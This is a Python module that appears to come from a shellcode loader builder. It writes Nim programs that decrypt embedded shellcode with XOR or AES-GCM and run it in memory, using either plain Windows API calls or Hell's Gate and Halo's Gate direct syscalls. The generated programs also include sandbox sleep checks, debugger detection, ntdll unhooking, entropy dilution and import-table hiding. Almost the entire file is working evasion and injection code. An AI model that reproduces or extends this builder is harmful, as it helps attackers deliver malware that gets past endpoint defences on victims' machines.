import modules.cypher as cypher
import modules.dll as dll
import modules.halos_gate as halos_gate
import modules.hells_gate as hells_gate
import modules.iat as iat
import modules.unhooking as unhooking

def add_import():
    return"""
import winim
import times
import os
import nimcrypto
import nimcrypto/[rijndael, bcmode]

    """

def generate_main_function(evasion_options,encryption_options):

    main=["proc Main() ="]
    
    if encryption_options["xor"]:
        main.extend(["  let shellcode = xor_tab(shellcode)"]),
    elif encryption_options["aes"]:
        main.extend([
            "  # Configuration AES",
            "  var iv = initial_vector()",
            "  var key = generate_key()",
            "  var tag: array[16, byte]",
            "  var shellcode_enc: array[shellcode.len, byte]",
            "  ",
            "  # Chiffrement",
            "  var ctx: GCM[aes256]",
            "  ctx.init(key, iv, @[])",
            "  ctx.encrypt(shellcode, shellcode_enc)",
            "  ctx.getTag(tag)",
            "  ctx.clear()",
            ""
        ])

    if evasion_options["bypass"]:
            main.extend([
                "  let time_to_wait = 2.0",
                "  let start = epochTime()",
                "  sleep(int(time_to_wait * 1000))",
                "  let now = epochTime()",
                "  if now - start < time_to_wait:",
                "    quit(0)",
                "  discard check_debbuging()"
                ])
    if evasion_options["fiber"]:
        main.extend([
            "  fiber_execute_shellcode()"
        ])
    if evasion_options["unhooking"]:
        main.extend([
            "  var result = ntdllUnhook()"       
        ])
    if evasion_options["entropy"]:
        main.extend([
            "  entropyDilution()"       
        ])
    if evasion_options["iat"] and not evasion_options["dll"]:
        main.extend([
            f"  let kernel32 = LoadLibraryA(\"kernel32.dll\")",
            "",
            f"  let allocated = iat_VirtualAlloc(kernel32, shellcode.len)",
            "",
            f"  copyMem(allocated, unsafeAddr shellcode[0], shellcode.len)",
            "",
            "  var oldProtect: DWORD",
            f"  discard iat_VirtualProtect(kernel32,allocated, cast[SIZE_T](shellcode.len), PAGE_EXECUTE_READ, addr oldProtect)",
            "",
            "  var threadId: DWORD",
            "  let thread = iat_CreateThread(kernel32,addr threadId,cast[LPTHREAD_START_ROUTINE](allocated))",
            "",
            "  if thread == 0:",
            "    echo \"Thread creation failed\"",
            "    quit(1)",
            "",
            "  discard WaitForSingleObject(thread, INFINITE)",
            "  discard CloseHandle(thread)"
        ])
    elif evasion_options["hellsgate"]:
        main.extend([
            "  var baseAddress: PVOID = nil",
            "  var size: SIZE_T = shellcode.len",
            "  var oldProtect: ULONG = 0",
            "  var hThread: HANDLE = 0",
            "",
            "  NtAllocateVirtualMemorySSN = ft_get_syscall_id(\"NtAllocateVirtualMemory\")",
            "  NtProtectVirtualMemorySSN = ft_get_syscall_id(\"NtProtectVirtualMemory\")",
            "  NtCreateThreadExSSN = ft_get_syscall_id(\"NtCreateThreadEx\")",
            "",
            "  var status = ft_NtAllocateVirtualMemory(",
            "    cast[HANDLE](-1),",
            "    addr baseAddress,",
            "    0,",
            "    addr size,",
            "    MEM_COMMIT or MEM_RESERVE,",
            "    PAGE_EXECUTE_READWRITE)",
            "",
            "  copyMem(baseAddress, unsafeAddr shellcode[0], shellcode.len)",
            "",
            "  status = ft_NtProtectVirtualMemory(",
            "    cast[HANDLE](-1),",
            "    addr baseAddress,",
            "    addr size,",
            "    PAGE_EXECUTE_READ,",
            "    addr oldProtect)",
            "",
            "  status = ft_NtCreateThreadEx(",
            "    addr hThread,",
            "    0x1FFFFF,",
            "    nil,",
            "    cast[HANDLE](-1),",
            "    cast[pointer](baseAddress),",
            "    nil, 0, 0, 0, 0, nil)",
            "",
            "  WaitForSingleObject(hThread, INFINITE)",
            "  discard CloseHandle(hThread)"
        ])
    elif evasion_options["halosgate"]:
        main.extend([
            "  var baseAddress: PVOID = nil",
            "  var size: SIZE_T = shellcode.len",
            "  var oldProtect: ULONG = 0",
            "  var hThread: HANDLE = 0",
            "",
            "  (NtAllocateVirtualMemorySSN, NtAllocateVirtualMemoryAddress) = ft_halo_gate(\"NtAllocateVirtualMemory\")",
            "  (NtProtectVirtualMemorySSN, NtProtectVirtualMemoryAddress) = ft_halo_gate(\"NtProtectVirtualMemory\")",
            "  (NtCreateThreadExSSN, NtCreateThreadExAddress) = ft_halo_gate(\"NtCreateThreadEx\")",
            "",
            "  var status = ft_NtAllocateVirtualMemoryHalo(",
            "    cast[HANDLE](-1),",
            "    addr baseAddress,",
            "    0,",
            "    addr size,",
            "    MEM_COMMIT or MEM_RESERVE,",
            "    PAGE_EXECUTE_READWRITE)",
            "",
            "  copyMem(baseAddress, unsafeAddr shellcode[0], shellcode.len)",
            "",
            "  status = ft_NtProtectVirtualMemoryHalo(",
            "    cast[HANDLE](-1),",
            "    addr baseAddress,",
            "    addr size,",
            "    PAGE_EXECUTE_READ,",
            "    addr oldProtect)",
            "",
            "  status = ft_NtCreateThreadExHalo(",
            "    addr hThread,",
            "    0x1FFFFF,",
            "    nil,",
            "    cast[HANDLE](-1),",
            "    cast[pointer](baseAddress),",
            "    nil, 0, 0, 0, 0, nil)",
            "",
            "  WaitForSingleObject(hThread, INFINITE)",
            "  discard CloseHandle(hThread)"
        ])

    if evasion_options["default"]:
        main.extend([
            "  let processId = GetCurrentProcessId()",
            "  echo \"Current process ID: \", processId",
            "  ",
            "  # Allouer mémoire",
            "  var allocated: LPVOID = VirtualAlloc(nil, shellcode.len, MEM_COMMIT, PAGE_READWRITE)",
            "  # Copier le shellcode obfusqué",
            "  copyMem(allocated, unsafeAddr shellcode[0], shellcode.len)",
            "  ",
            "  var oldProtect: DWORD",
            "  ",
            "  discard VirtualProtect(allocated , cast[SIZE_T](shellcode.len), ",
            "                         PAGE_EXECUTE_READ, addr oldProtect)",
            "  ",
            "  # Créer le thread",
            "  var threadId: DWORD",
            "  let thread = CreateThread(",
            "    nil,",
            "    0,",
            "    cast[LPTHREAD_START_ROUTINE](allocated),",
            "    nil,",
            "    0,",
            "    addr threadId",
            "  )",
            "  ",
            "  if thread == 0:",
            "    echo \"Thread creation failed\"",
            "    discard VirtualFree(allocated, 0, MEM_RELEASE)",
            "    return",
            "  ",
            "  echo \"Thread created with ID: \", threadId",
            "  discard WaitForSingleObject(thread, INFINITE)",
            "  discard CloseHandle(thread)",
            "  ",
            "  # Nettoyer",
            "  discard VirtualFree(allocated, 0, MEM_RELEASE)"
        ])

    main.extend([
        "",
        "when isMainModule:",
        "  Main()"
        ])
    return "\n".join(main)


